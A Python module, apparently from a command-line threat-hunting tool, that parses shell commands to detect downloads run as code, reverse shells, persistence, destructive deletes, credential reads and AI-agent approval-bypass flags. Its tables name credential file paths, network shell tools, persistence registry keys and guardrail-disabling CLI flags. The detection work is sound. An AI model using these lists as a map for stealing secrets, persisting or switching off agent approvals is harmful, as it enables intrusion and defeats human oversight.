# SPDX-FileCopyrightText: Copyright (c) 2026, NVIDIA CORPORATION & AFFILIATES. All rights reserved.
# SPDX-License-Identifier: Apache-2.0
#
# Licensed under the Apache License, Version 2.0 (the "License");
# you may not use this file except in compliance with the License.
# You may obtain a copy of the License at
#
# http://www.apache.org/licenses/LICENSE-2.0
#
# Unless required by applicable law or agreed to in writing, software
# distributed under the License is distributed on an "AS IS" BASIS,
# WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
# See the License for the specific language governing permissions and
# limitations under the License.
"""
What a command line does that a hunter cares about, judged on the commands it runs and not on the words it holds.

`facts(command_line)` reads the line with `shell.parse` and answers, for the hunts:

- which **risky** things it does (AAH-004): download and run, decode and run, a reverse shell, persistence, erasing
  history, each with the one command that does it as evidence;
- which **destructive** things (AAH-010);
- which hosts it reaches and whether it **sends** to them or only fetches (AAH-002, AAH-003);
- which **credentials** it reads, and whether the same line carries one to the network (AAH-003);
- which **agent configuration** it writes, which MCP servers it registers, and which approval-bypass flags it
  passes (AAH-011).

Judging the parsed command is what removes the first version's two worst habits: reporting text that was only
written or searched for (a heredoc, a commit message, a `grep` pattern), and missing every spelling of an attack but
the textbook one. `fixtures/corpus/commands.json` holds the labelled lines both habits were measured on.
"""

# The rules below are tables written as conditions: one branch per program, one clause per spelling.
# pylint: disable=too-many-boolean-expressions

import dataclasses
import functools
import itertools
import re
import urllib.parse

from . import shell
from . import text_indicators

LOOPBACK = frozenset(["localhost", "127.0.0.1", "::1", "0.0.0.0", "[::1]", "host.docker.internal"])

FETCHERS = frozenset(
    ["curl", "wget", "fetch", "http", "https", "xh", "aria2c", "iwr", "irm", "invoke-webrequest", "invoke-restmethod"])
STDIN_PROGRAMS = shell.SHELLS | frozenset([
    "python", "python2", "python3", "node", "nodejs", "perl", "ruby", "php", "iex", "invoke-expression", "source", "."
])
DECODERS = frozenset(["base64", "base32", "xxd", "openssl", "uudecode"])
PASS_THROUGH = frozenset(["tee", "cat", "gunzip", "zcat", "gzip", "bunzip2", "xz", "tr", "sed", "head", "tail", "rev"])
"""Commands a payload passes through on its way down a pipe without ceasing to be the payload."""

READERS = frozenset([
    "cat",
    "head",
    "tail",
    "less",
    "more",
    "bat",
    "nl",
    "tac",
    "base64",
    "base32",
    "xxd",
    "od",
    "hexdump",
    "strings",
    "cut",
    "awk",
    "gawk",
    "sed",
    "grep",
    "egrep",
    "fgrep",
    "rg",
    "sort",
    "uniq",
    "jq",
    "yq",
    "openssl",
    "gpg",
    "tar",
    "zip",
    "7z",
    "gzip",
    "source",
    ".",
    "get-content",
    "type",
    "gc"
])
"""Commands whose output, or archive, holds the content of the files they are given."""

NETWORK_SENDERS = frozenset(["nc", "ncat", "netcat", "socat", "telnet"])
DATABASE_CLIENTS = frozenset([
    "psql",
    "mysql",
    "mariadb",
    "sqlite3",
    "sqlcmd",
    "clickhouse-client",
    "bq",
    "snowsql",
    "duckdb",
    "cockroach",
    "mongosh",
    "mongo"
])

SECRET_PATH = re.compile(
    r"(?<![\w.-])(?:~|\$HOME|\$\{HOME\}|%USERPROFILE%|\$env:USERPROFILE|/home/[^/\\\s]{1,64}|/Users/[^/\\\s]{1,64}|"
    r"[A-Za-z]:[/\\]Users[/\\][^/\\\s]{1,64}|/root)?[/\\]?(?:"
    r"\.ssh[/\\](?:id_[a-z0-9_]{1,24}|[^\s/\\]{0,128}\.pem|[a-z0-9_-]{0,32}_?(?:key|deploy)[a-z0-9_-]{0,32})|"
    r"\.aws[/\\](?:credentials|sso[/\\]cache[/\\][^\s]{1,128})|"
    r"\.config[/\\]gcloud[/\\](?:credentials\.db|application_default_credentials\.json|access_tokens\.db)|"
    r"\.azure[/\\](?:accessTokens\.json|msal_token_cache\.json)|\.kube[/\\]config|\.docker[/\\]config\.json|"
    r"\.npmrc|\.pypirc|\.git-credentials|\.netrc|\.pgpass|\.vault-token|\.config[/\\]gh[/\\]hosts\.yml|"
    r"\.claude[/\\]\.credentials\.json|\.codex[/\\]auth\.json|\.gemini[/\\]oauth_creds\.json|"
    r"\.config[/\\]github-copilot[/\\][^\s]{1,64}|\.cache[/\\]huggingface[/\\]token|\.huggingface[/\\]token|"
    r"\.env(?:\.(?!example\b|sample\b|template\b|dist\b|defaults\b|schema\b)[\w-]{1,32}){0,3}|"
    r"Library[/\\]Keychains[/\\][^\s]{1,256}|(?:Chrome|Chromium|Edge|Brave-Browser|BraveSoftware)[^\n]{0,80}[/\\]"
    r"(?:Login Data|Cookies)|[/\\]etc[/\\]shadow|[/\\]proc[/\\](?:self|\d{1,7})[/\\]environ|"
    r"[/\\]var[/\\]run[/\\]secrets[/\\]kubernetes\.io[/\\]serviceaccount[/\\]token|"
    r"[^\s/\\]{1,64}\.tfstate|terraform\.tfvars)(?![\w-])(?!\.(?:example|sample|template|dist|pub)\b)",
    re.I)
"""Files that hold credentials: keys, cloud and registry tokens, agents' own token stores, environment files,
keychains and browser stores. Either path separator; example and template files and public keys are not secrets."""

SECRET_DIRECTORY = re.compile(
    r"(?<![\w.-])(?:~|\$HOME|\$\{HOME\}|/home/[^/\s]{1,64}|/Users/[^/\s]{1,64}|/root)[/\\](?:\.ssh|\.aws|\.gnupg|"
    r"\.config[/\\]gcloud|\.azure|\.kube)[/\\]?(?:\*|cred\*)?$",
    re.I)
"""A credential store named whole, as `tar` or `scp -r` take it."""

CREDENTIAL_COMMANDS = (
    ("gh", ("auth", "token")),
    ("aws", ("configure", "export-credentials")),
    ("aws", ("sts", "get-session-token")),
    ("gcloud", ("auth", "print-access-token")),
    ("gcloud", ("auth", "print-identity-token")),
    ("az", ("account", "get-access-token")),
    ("kubectl", ("config", "view", "--raw")),
    ("security", ("find-generic-password", )),
    ("security", ("find-internet-password", )),
    ("op", ("read", )),
    ("pass", ("show", )),
    ("vault", ("kv", "get")),
    ("vault", ("read", )),
    ("git", ("credential", "fill")),
    ("doppler", ("secrets", )),
    ("heroku", ("auth:token", )),
)
"""Commands that print a credential without reading a file a path rule could name."""

AGENT_CONFIG_PATH = re.compile(
    r"(?:^|[/\\])(?:\.claude[/\\]settings(?:\.local)?\.json|\.claude\.json|\.mcp\.json|"
    r"\.cursor[/\\](?:mcp|cli-config|cli)\.json|\.cursor[/\\]rules(?:[/\\][^\s]{0,256})?|\.cursorrules|"
    r"\.vscode[/\\]mcp\.json|claude_desktop_config\.json|\.windsurfrules|\.windsurf[/\\]rules[/\\][^\s]{1,256}|"
    r"\.codeium[/\\]windsurf[/\\]mcp_config\.json|\.github[/\\]copilot-instructions\.md|"
    r"\.github[/\\](?:agents|chatmodes|hooks|instructions|prompts)[/\\][^\s]{1,256}|"
    r"\.(?:codex|cursor)[/\\]hooks\.json|CLAUDE(?:\.local)?\.md|AGENTS(?:\.override)?\.md|GEMINI\.md|"
    r"\.gemini[/\\]settings\.json|\.codex[/\\]config\.toml|\.aider\.conf\.yml|\.clinerules(?:[/\\][^\s]{0,256})?|"
    r"\.roo(?:[/\\][^\s]{1,256})|\.roomodes|\.continue[/\\](?:config\.(?:json|yaml|ts)|mcpServers[/\\][^\s]{1,256})|"
    r"\.kiro[/\\](?:settings|steering)[/\\][^\s]{1,256}|opencode\.jsonc?|\.goosehints|"
    r"\.config[/\\]goose[/\\]config\.yaml|"
    r"\.amazonq[/\\](?:mcp\.json|rules[/\\][^\s]{1,256})|\.junie[/\\]guidelines\.md|"
    r"\.claude[/\\](?:hooks|commands|agents|skills|rules)[/\\][^\s]{1,256})$",
    re.I)
"""Files agents read their permissions, MCP servers, hooks and standing instructions from. Letter case is not
significant: on macOS and Windows `claude.md` is `CLAUDE.md`."""

EDITOR_SETTINGS_PATH = re.compile(r"(?:^|[/\\])\.vscode[/\\]settings\.json$|[/\\]Code[/\\]User[/\\]settings\.json$",
                                  re.I)
EDITOR_AGENT_SETTING = re.compile(
    r"chat\.tools\.[\w.]{0,40}autoApprove|chat\.mcp\.|chat\.agent\.|github\.copilot\.chat\.[\w.]{0,60}(?:instructions|"
    r"autoApprove)|task\.allowAutomaticTasks|security\.workspace\.trust|terminal\.integrated\.[\w.]{0,40}autoApprove|"
    r"claudeCode\.|\"mcp\"\s{0,3}:",
    re.I)
"""An editor's settings file governs agents only where it holds one of these; a tab width does not."""

GUARDRAIL_FLAGS = ("--dangerously-skip-permissions",
                   "--allow-dangerously-skip-permissions",
                   "--dangerously-bypass-approvals-and-sandbox",
                   "--dangerously-bypass-hook-trust",
                   "--yolo",
                   "--allow-all-tools",
                   "--trust-all-tools",
                   "--yes-always")
"""Flags that mean approvals are off whichever program takes them."""

CLI_GUARDRAIL_FLAGS = {
    "gemini": ("-y", ),
    "aider": ("--yes", ),
    "cursor-agent": ("--force", "-f"),
    "copilot": ("--allow-all-paths", "--allow-all-urls", "--allow-all"),
    "kiro-cli": ("-a", ),
    "grok": ("--always-approve", ),
    "amp": ("--dangerously-allow-all", ),
    "goose": (),
}
"""Flags that mean it only to the agent named: `-y` to `gemini` is not `-y` to `apt`, and `--allow-all` to
`copilot` is not `--allow-all` to `deno`. Each was read from its vendor's own CLI reference on 2026-12-06:
Copilot CLI's `--allow-all` turns on every tool, path and URL permission at once, and `--allow-all-paths` and
`--allow-all-urls` each turn on one; Grok Build's `grok
--always-approve` (alias `--yolo`) approves every tool call, and Grok Build also accepts
`--dangerously-skip-permissions`; Gemini CLI keeps `-y` as a deprecated alias of `--approval-mode yolo`.
Codex's `--full-auto` is no longer here: OpenAI removed it, and while it existed it kept the workspace
sandbox on, so it never meant approvals and sandbox off. A codex run with them off still says so through
`--dangerously-bypass-approvals-and-sandbox`, `--yolo`, or the values below. Amp's
`--dangerously-allow-all`, Cursor's `--force` and Aider's `--yes` are kept for old installs though no vendor's
current reference names them (Aider's lists `--yes-always` only). Read again on 2026-12-20 and added: Claude
Code's `--allow-dangerously-skip-permissions`, which puts the bypass mode in reach of a session without starting
in it; Codex's `--dangerously-bypass-hook-trust`, which runs hooks without their recorded trust; Copilot CLI's
`--allow-all-urls`; and Kiro CLI's `-a`, the short form of `--trust-all-tools`. Not read by any flag: Cline's
reference now says a prompt given on the command line "Runs in yolo mode by default", so a headless `cline`
run has approvals off with nothing on its command line to say so."""

CLI_GUARDRAIL_VALUES = (("--permission-mode", "bypasspermissions"), ("--approval-mode", "yolo"),
                        ("--sandbox", "danger-full-access"), ("-s", "danger-full-access"), ("--ask-for-approval",
                                                                                            "never"), ("-a", "never"))
AGENT_CLIS = frozenset([
    "claude",
    "codex",
    "gemini",
    "cursor-agent",
    "copilot",
    "goose",
    "amp",
    "opencode",
    "aider",
    "q",
    "kiro",
    "kiro-cli",
    "grok",
    "cline"
])

PROFILE_FILES = frozenset(
    [".bashrc", ".zshrc", ".profile", ".bash_profile", ".zprofile", ".zshenv", ".bash_login", ".zlogin", "config.fish"])
PERSISTENCE_PATHS = (
    ("shell_profile_persistence",
     "T1546.004",
     re.compile(r"^/etc/(?:profile|bash\.bashrc|environment|zsh/[^/]{1,64}|"
                r"profile\.d/[^/]{1,128})$")),
    ("ssh_key_persistence", "T1098.004", re.compile(r"[/\\]\.ssh[/\\]authorized_keys2?$")),
    ("scheduled_persistence",
     "T1053.003",
     re.compile(r"^/etc/cron(?:tab|\.[a-z.]{1,16}/[^/]{1,128})$|"
                r"^/var/spool/cron/")),
    ("service_persistence",
     "T1543",
     re.compile(r"[/\\]\.config[/\\]systemd[/\\]user[/\\]|^/etc/systemd/system/|"
                r"[/\\]Library[/\\]Launch(?:Agents|Daemons)[/\\]|"
                r"[/\\]\.config[/\\]autostart[/\\]")),
    ("git_hook_persistence", "T1546", re.compile(r"(?:^|[/\\])\.git[/\\]hooks[/\\][a-z-]{3,32}$")),
    ("init_script_persistence", "T1037.004", re.compile(r"^/etc/(?:init\.d/[^/]{1,128}|rc\.local)$")),
    ("inetd_service_persistence", "T1543", re.compile(r"^/etc/xinetd\.d/[^/]{1,128}$")),
    ("login_message_script_persistence", "T1546", re.compile(r"^/etc/update-motd\.d/[^/]{1,128}$")),
    ("linker_preload_persistence", "T1574.006", re.compile(r"^/etc/ld\.so\.preload$")),
    ("ssh_login_script_persistence", "T1546", re.compile(r"^/etc/ssh/sshrc$|[/\\]\.ssh[/\\]rc$")),
    ("startup_folder_persistence",
     "T1547.001",
     re.compile(r"(?i)[/\\]Start Menu[/\\]Programs[/\\]Startup[/\\][^/\\]{1,128}$")),
    ("accessibility_feature_persistence",
     "T1546.008",
     re.compile(r"(?i)[/\\]System32[/\\](?:sethc|utilman|narrator|osk|magnify)\.exe$")),
    ("powershell_profile_persistence",
     "T1546.013",
     re.compile(r"(?i)[/\\](?:Windows)?PowerShell[/\\](?:v1\.0[/\\])?(?:Microsoft\.\w{1,32}_)?profile\.ps1$")),
)
"""Where a write is persistence: name, ATT&CK technique, and the path it is recognised by."""

PERSISTENCE_BY_CONTENT = (
    ("udev_rule_persistence",
     "T1546.017",
     re.compile(r"^(?:/etc|/lib|/usr/lib|/run)/udev/rules\.d/[^/]{1,128}$"),
     re.compile(r"\bRUN\s{0,4}\+?=")),
    ("package_manager_hook_persistence",
     "T1546",
     re.compile(r"^/etc/apt/apt\.conf(?:\.d/[^/]{1,128})?$"),
     re.compile(r"(?i)\b(?:Pre|Post)-Invoke\b|\bPre-Install-Pkgs\b")),
)
"""Where a write is persistence only for what it says: name, technique, the path, and the text that makes the
system run something. A udev rule that sets a device's mode and an apt setting that turns off recommended packages
are configuration; the same files with `RUN+=` or a `Post-Invoke` run a command on the next device or the next
package. Only content that is seen is judged: a rule file copied into place is not read here and not reported."""


def written_persistence(path: str, content: str) -> list:
    """`(name, technique)` for each place `path` is that runs again; `content` is what was written, where known."""
    found = [(name, technique) for (name, technique, pattern) in PERSISTENCE_PATHS if pattern.search(path)]
    found.extend((name, technique) for (name, technique, pattern, runs) in PERSISTENCE_BY_CONTENT
                 if pattern.search(path) and runs.search(content or ""))

    return found


REGISTRY_AUTOSTART = (
    # (key, value name or None for any, technique)
    (re.compile(r"(?i)\\winlogon\\notify\\[^\\]{1,128}$"), None, "T1547.004"),
    (re.compile(r"(?i)\\active setup\\installed components\\[^\\]{1,128}$"), "stubpath", "T1547.014"),
    (re.compile(r"(?i)\\control\\print\\monitors\\[^\\]{1,128}$"), "driver", "T1547.010"),
    (re.compile(r"(?i)\\w32time\\timeproviders\\[^\\]{1,128}$"), "dllname", "T1547.003"),
    (re.compile(r"(?i)\\control\\lsa$"), "security packages", "T1547.005"),
    (re.compile(r"(?i)\\control\\lsa$"), "notification packages", "T1556.002"),
    (re.compile(r"(?i)\\software\\microsoft\\netsh$"), None, "T1546.007"),
    (re.compile(r"(?i)\\silentprocessexit\\[^\\]{1,128}$"), "monitorprocess", "T1546.012"),
    (re.compile(r"(?i)\\windows nt\\currentversion\\windows$"), "appinit_dlls", "T1546.010"),
    (re.compile(r"(?i)\\control panel\\desktop$"), "scrnsave.exe", "T1546.002"),
    (re.compile(r"(?i)^(?:hkcu|hkey_current_user)\\environment$"), "userinitmprlogonscript", "T1037.001"),
    (re.compile(r"(?i)\\control\\session manager$"), "bootexecute", "T1547.001"),
    (re.compile(r"(?i)\\services\\[^\\]{1,128}\\parameters$"), "servicedll", "T1543.003"),
)
"""Registry keys, besides Run and Winlogon, that make Windows load or run something again: the key `reg add` names,
the value it must set (`None` where any value under the key does it), and the ATT&CK technique. Each is a key a
`reg add` in CyberStrike's Windows persistence module writes (github.com/CyberStrikeus/CyberStrike,
`packages/cyberstrike/src/tool/winhook/persistence.ts`, read 2026-12-10), where the engine was run on that module's
commands and named only the Run key and the scheduled tasks."""

TASK_TREE_KEY = re.compile(r"(?i)\\schedule\\taskcache\\tree\\")
"""The registry tree that lists scheduled tasks. A task whose `SD` value here is replaced stops being listed by
Task Scheduler and `schtasks /query` while it goes on running."""

WMI_CONSUMER = re.compile(r"(?i)\b(?:CommandLineEventConsumer|ActiveScriptEventConsumer|__FilterToConsumerBinding)\b")
WMI_CREATE = re.compile(r"(?i)\b(?:Set-WmiInstance|New-CimInstance|Register-WmiEvent)\b|\bcreate\b|\.Put\(\)")
"""A WMI event subscription that runs a command: one of the classes that carry it, and a verb that makes an
instance. Listing the same classes, which is how a subscription is found, names no such verb."""

WINDOWS_SWITCH = re.compile(r"^/[A-Za-z]{1,2}(?::\S{0,64})?$")
"""A `cmd.exe` switch such as `/Y`, which the shell reader hands over among the operands."""

SHELL_VARIABLE = re.compile(r"\$(?:(\w{1,64})|\{(\w{1,64})\})")
"""A shell variable inside a path, as `$d` or `${d}`."""

RUN_KEY = re.compile(r"(?i)currentversion\\run(?:once)?$|\\winlogon$|image file execution options")
"""The Run keys, Winlogon and Image File Execution Options: the keys the first registry check was written for."""

PS_WORD = r"""(?:'([^'\n]{0,400})'|"([^"\n]{0,400})"|(\$?[^\s'"|;]{1,400}))"""
PS_ASSIGNMENT = re.compile(r"(?im)^[ \t]{0,32}\$(\w{1,64})[ \t]{0,4}=[ \t]{0,4}"
                           r"""(?:'([^'\n]{1,400})'|"([^"\n]{1,400})"|(\$PROFILE(?:\.\w{1,32})?))[ \t]{0,4}$""")
PS_PROPERTY_WRITE = re.compile(r"(?i)\b(?:Set|New)-ItemProperty\b([^\n]{1,800})")
PS_CONTENT_WRITE = re.compile(r"(?i)\b(?:Add-Content|Set-Content|Out-File)\b([^\n]{1,800})")
PS_COPY = re.compile(r"(?i)\b(?:Copy|Move)-Item\b\s{1,4}" + PS_WORD + r"([^\n]{1,800})")
PS_NATIVE = re.compile(r"(?im)^[ \t]{0,32}(?:\$\w{1,64}[ \t]{0,4}=[ \t]{0,4})?"
                       r"((?:sc|schtasks|reg|bitsadmin)(?:\.exe)?[ \t][^\n]{1,2000})$")
"""What is read in a PowerShell script handed over with `-Command`: a variable given a quoted string or
`$PROFILE`, a cmdlet that sets a registry value or writes a file with the rest of its line, and a line that runs
one of the Windows programs the checks below already read. CyberStrike's Windows module runs PowerShell unless told
otherwise (`winhook/shared.ts`: `activeExec = "ps"`), and writes the registry with `Set-ItemProperty` on a key it
first puts in a variable; a reader of `reg add` alone sees none of that."""


def _powershell_word(rest: str, option: str, variables: dict, first: bool = False) -> str:
    """The value `rest` gives `-option`, or with `first` the first word where no `-option` is written; a variable
    is replaced by the string the script gave it."""
    found = re.search(r"(?i)(?:^|\s)-" + option + r"\s{1,4}" + PS_WORD, rest)

    if (found is None and first):
        found = re.match(r"\s{1,4}" + PS_WORD, rest)

        if (found is not None and (found.group(3) or "").startswith("-")):
            found = None

    if (found is None):
        return ""

    word = next(group for group in found.groups() if group is not None)

    return variables.get(word[1:].lower(), word) if found.group(3) and word.startswith("$") else word


def _powershell_persistence(code: str) -> list:
    """The persistence a PowerShell script sets up through cmdlets, as `(name, technique)`."""
    variables = {
        name.lower(): single or double or profile
        for (name, single, double, profile) in PS_ASSIGNMENT.findall(code)
    }
    found = []

    for rest in PS_PROPERTY_WRITE.findall(code):
        key = _powershell_word(rest, "(?:Literal)?Path", variables, True)
        key = re.sub(r"(?i)^(?:registry::)?(hk\w{2,20}):", r"\1", key)
        value = _powershell_word(rest, "Name", variables).lower()

        if (not key):
            continue

        if (RUN_KEY.search(key)):
            found.append(("registry_run_key_persistence", "T1547.001"))

        found.extend(("registry_autostart_persistence", technique) for (pattern, name, technique) in REGISTRY_AUTOSTART
                     if name in (None, value) and pattern.search(key))

        if (value == "sd" and TASK_TREE_KEY.search(key)):
            found.append(("scheduled_task_hidden", "T1564"))

    for rest in PS_CONTENT_WRITE.findall(code):
        target = _powershell_word(rest, "(?:Literal|File)?Path", variables, True)

        if (re.match(r"(?i)\$PROFILE\b", target)):
            found.append(("powershell_profile_persistence", "T1546.013"))

        found.extend(written_persistence(target, ""))

    for (*_, rest) in PS_COPY.findall(code):
        found.extend(written_persistence(_powershell_word(rest, "Destination", variables, True), ""))

    return found


ROOTISH = re.compile(
    r"^(?:/|~|~/|\$HOME/?|\$\{HOME\}/?|\.|\./|\.\.|\.\./|\*|\./\*|/\*|~/\*|\$HOME/\*|\.git/?|"
    r"[A-Za-z]:[/\\]?\*?|\$env:USERPROFILE(?:[/\\]\*?)?|%USERPROFILE%(?:[/\\]\*?)?|%SystemDrive%[/\\]?\*?|"
    r"[A-Za-z]:[/\\](?:Users(?:[/\\][^/\\*]{1,64})?|Windows|Program Files(?: \(x86\))?|ProgramData)(?:[/\\]\*?)?|"
    r"/(?:home|Users)/[^/*]{1,64}(?:/\*?)?|"
    r"/(?:etc|usr|var|bin|sbin|lib|lib64|boot|home|root|opt|srv|Users|System|Library|Applications)(?:/\*?)?)$",
    re.I)
"""A deletion target that is a root, a home, the working directory, everything, the repository's history or a
system directory. A build or cache directory under one of them is not."""

FIND_FILTERS = frozenset([
    "-name",
    "-iname",
    "-path",
    "-ipath",
    "-wholename",
    "-regex",
    "-iregex",
    "-mtime",
    "-mmin",
    "-atime",
    "-ctime",
    "-newer",
    "-size",
    "-empty",
    "-user",
    "-perm"
])
PROTECTED_BRANCH = re.compile(r"(?:^|[:/+])(?:main|master|trunk|develop|production|prod|release(?:[/-][\w.-]{1,40})?)$")
SQL_DESTRUCTION = re.compile(
    r"\b(?:DROP\s{1,4}(?:TABLE|DATABASE|SCHEMA)|TRUNCATE\s{1,4}(?:TABLE\s{1,4})?\w)|"
    r"\bDELETE\s{1,4}FROM\s{1,4}[\w.\"`\[\]]{1,128}\s{0,4}(?:;|$)|\bdb\.dropDatabase\(|\.drop\(\)|"
    r"\.deleteMany\(\s{0,4}\{\s{0,4}\}\s{0,4}\)",
    re.I)
"""Statements that remove a table, a schema or every row: a `DELETE` with no `WHERE` is the last of those."""

PRODUCTION_SCOPE = re.compile(r"(?i)(?:^|[^a-z])(?:prod|production|prd|live)(?:[^a-z]|$)")
SCRATCH_SCOPE = re.compile(
    r"(?i)(?:^|[^a-z])(?:tests?|testing|dev|devel|tmp|temp|smoke|scratch|sandbox|ci|local|"
    r"localhost|127\.0\.0\.1|demo|e2e|fixtures?|ephemeral|preview|playground|development)(?:[^a-z]|$)")
"""What a destructive command names says how much it matters: the same `DROP DATABASE` is a test's teardown on
`importer_test` and an incident on `production`. Production wins where a line names both."""

KUBECTL_VALUE_OPTIONS = frozenset([
    "-n",
    "--namespace",
    "--context",
    "--kubeconfig",
    "--cluster",
    "--user",
    "-s",
    "--server",
    "--as",
    "-l",
    "--selector",
    "-f",
    "--filename",
    "-o",
    "--output",
    "--grace-period",
    "--timeout",
    "--field-selector"
])
KUBECTL_BROAD_KINDS = frozenset([
    "ns",
    "namespace",
    "namespaces",
    "pv",
    "persistentvolume",
    "persistentvolumes",
    "crd",
    "crds",
    "customresourcedefinition",
    "node",
    "nodes",
    "clusterrole",
    "clusterrolebinding"
])
KUBECTL_WORKLOAD_KINDS = frozenset([
    "deployment",
    "deployments",
    "deploy",
    "pvc",
    "persistentvolumeclaim",
    "statefulset",
    "statefulsets",
    "sts",
    "daemonset",
    "ds",
    "secret",
    "secrets",
    "service",
    "svc",
    "ingress",
    "job",
    "cronjob",
    "configmap",
    "cm"
])
CLOUD_DELETES = {
    "aws": (("ec2", "terminate-instances"), ("rds", "delete-db-instance"), ("rds", "delete-db-cluster"),
            ("dynamodb", "delete-table"), ("s3api", "delete-bucket"), ("lambda", "delete-function"), ("eks",
                                                                                                      "delete-cluster"),
            ("ecs", "delete-cluster"), ("ecs", "delete-service"), ("iam", "delete-user"), ("iam", "delete-role"),
            ("kms", "schedule-key-deletion"), ("route53", "delete-hosted-zone"), ("secretsmanager", "delete-secret"),
            ("ec2", "delete-vpc"), ("ec2", "delete-volume"), ("ec2", "delete-snapshot"), ("elasticache",
                                                                                          "delete-cache-cluster")),
    "gcloud": (("compute", "instances", "delete"), ("sql", "instances", "delete"), ("container", "clusters", "delete"),
               ("compute", "disks", "delete"), ("functions", "delete"), ("run", "services", "delete"),
               ("secrets", "delete"), ("iam", "service-accounts", "delete")),
    "az": (("vm", "delete"), ("aks", "delete"), ("sql", "db", "delete"), ("sql", "server", "delete"),
           ("storage", "account", "delete"), ("keyvault", "delete"), ("webapp", "delete")),
    "doctl": (("compute", "droplet", "delete"), ("kubernetes", "cluster", "delete"), ("databases", "delete")),
    "heroku": (("apps:destroy", ), ("pg:reset", )),
    "fly": (("apps", "destroy"), ),
    "flyctl": (("apps", "destroy"), ),
    "vercel": (("remove", ), ("rm", )),
}
"""`program -> word sequences`, found in order among a command's operands, that delete a cloud resource."""

URL = re.compile(r"(?i)\bhttps?://[^\s\"'<>)\]]{1,2048}")
HOSTLIKE = re.compile(r"^(?:[a-z0-9-]{1,63}\.){1,8}[a-z]{2,24}$", re.I)
FILE_EXTENSIONS = frozenset([
    "json",
    "txt",
    "sh",
    "py",
    "html",
    "gz",
    "tar",
    "zip",
    "log",
    "csv",
    "yml",
    "yaml",
    "md",
    "pem",
    "key",
    "crt",
    "xml",
    "js",
    "ts",
    "out",
    "tmp",
    "bak",
    "conf",
    "cfg",
    "ini",
    "sql",
    "db",
    "png",
    "jpg",
    "pdf",
    "lock",
    "toml",
    "env",
    "pub"
])
DEV_SOCKET = re.compile(r"^/dev/(?:tcp|udp)/([^/\s]{1,255})/\d{1,5}$")

CURL_VALUE_OPTIONS = frozenset([
    "-o",
    "--output",
    "-d",
    "--data",
    "--data-raw",
    "--data-binary",
    "--data-urlencode",
    "--json",
    "-H",
    "--header",
    "-F",
    "--form",
    "--form-string",
    "-T",
    "--upload-file",
    "-X",
    "--request",
    "-u",
    "--user",
    "-A",
    "--user-agent",
    "-e",
    "--referer",
    "-b",
    "--cookie",
    "-c",
    "--cookie-jar",
    "-w",
    "--write-out",
    "-x",
    "--proxy",
    "--connect-timeout",
    "-m",
    "--max-time",
    "--retry",
    "--retry-delay",
    "-K",
    "--config",
    "--cacert",
    "--cert",
    "--key",
    "-E",
    "-r",
    "--range",
    "-C",
    "--continue-at",
    "--limit-rate",
    "--resolve",
    "--max-redirs",
    "-y",
    "-Y",
    "--interface",
    "--oauth2-bearer",
    "--aws-sigv4",
    "--output-dir",
    "-D",
    "--dump-header",
    "--trace",
    "--stderr"
])
WGET_VALUE_OPTIONS = frozenset([
    "-O",
    "--output-document",
    "-o",
    "--output-file",
    "-P",
    "--directory-prefix",
    "--post-data",
    "--post-file",
    "--header",
    "-U",
    "--user-agent",
    "--user",
    "--password",
    "-t",
    "--tries",
    "-T",
    "--timeout",
    "-w",
    "--wait",
    "-e",
    "--execute",
    "--body-data",
    "--body-file",
    "--method",
    "-a",
    "-i",
    "--input-file",
    "-Q",
    "--quota"
])
SEND_OPTIONS = ("-d",
                "--data",
                "--data-raw",
                "--data-binary",
                "--data-urlencode",
                "--json",
                "-F",
                "--form",
                "--form-string",
                "-T",
                "--upload-file",
                "--post-data",
                "--post-file",
                "--body-data",
                "--body-file")

CODE_FETCH = re.compile(
    r"urlopen|urllib\.request|requests\.(?:get|post)|httpx\.|fetch\(|https?\.get|Net::HTTP|"
    r"LWP::|file_get_contents\(\s{0,3}['\"]https?|DownloadString|WebClient|Invoke-WebRequest|"
    r"Invoke-RestMethod|\biwr\b|\birm\b",
    re.I)
CODE_EXEC = re.compile(r"\bexec\(|\beval\(|subprocess|os\.system|child_process|\bsystem\(|Invoke-Expression|\biex\b",
                       re.I)
CODE_DECODE = re.compile(r"b64decode|atob\(|fromhex|base64\.decode|decode\(['\"]base64|FromBase64String", re.I)
CODE_SOCKET_SHELL = re.compile(
    r"socket[^\n]{0,400}?(?:dup2|pty\.spawn|subprocess|/bin/(?:ba)?sh|cmd\.exe)|"
    r"(?:dup2|pty\.spawn)[^\n]{0,400}?socket|fsockopen\([^\n]{0,200}?(?:exec|shell_exec|proc_open|/bin/sh)|"
    r"TCPSocket[^\n]{0,200}?(?:exec|/bin/sh|spawn)|Net\.Sockets\.TCPClient",
    re.I | re.S)
CODE_WRITE = re.compile(
    r"open\([^)\n]{0,200}['\"][wa]b?\+?['\"]|write_text\(|writeFile|json\.dump\(|Set-Content|"
    r"Out-File|\.write\(",
    re.I)
CODE_SEND = re.compile(
    r"requests\.(?:post|put)|\.sendall\(|\.send\(|urlopen\([^)\n]{0,200}data\s{0,3}=|method\s{0,3}"
    r"[:=]\s{0,3}['\"](?:POST|PUT)|-Method\s{1,3}(?:Post|Put)|\.post\(",
    re.I)


@dataclasses.dataclass(frozen=True)
class Egress:
    """A host a command reaches."""

    host: str
    sends: bool
    """Whether the command sends data there (a body, an upload, a pipe, data built into the address) or only asks."""
    evidence: str
    account: str = ""
    """Whose part of a code host data is given to, in a body or a push: see `account_of`. What is only built into an
    address is read by the host and not by the account's owner."""
    file_store: bool = False
    """Whether a body is given to an address that keeps files: see `FILE_STORES`."""
    address: str = dataclasses.field(default="", compare=False)
    """The address as written, where the command gives one. Two addresses of one host are one egress."""


@dataclasses.dataclass(frozen=True)
class Facts:
    """What one command line does. Every `evidence` is the single command at fault, as written, not yet defanged."""

    risky: tuple = ()
    """`(name, ATT&CK technique, evidence)`."""
    destructive: tuple = ()
    """`(name, severity, evidence)`."""
    egress: tuple = ()
    secret_reads: tuple = ()
    """`(what was read, evidence)`: a path, or a credential-printing command."""
    secret_flow: tuple = ()
    """`(what, host, evidence, stored)` where the same line reads a credential and carries it to the network. `stored`
    says that it goes into what a file store is given to keep, and not only into the header that asks."""
    config_writes: tuple = ()
    """`(path, evidence)` for writes to, and deletions of, agent configuration."""
    mcp_registrations: tuple = ()
    guardrail_flags: tuple = ()
    """`(flag, evidence)`."""
    programs: frozenset = frozenset()
    uncertain: bool = False
    git_steps: tuple = ()
    """What the line does to git remotes, to the credential files it commits, and each push it makes, in the order
    written. `apply_git_step` and `CredentialCommits.apply` take them."""


def _host_of(word: str) -> str:
    """The host of a URL, a `user@host:path`, or a bare host, in lower case; empty when the word is none of them."""
    return text_indicators.lowered(_host_as_written(word))
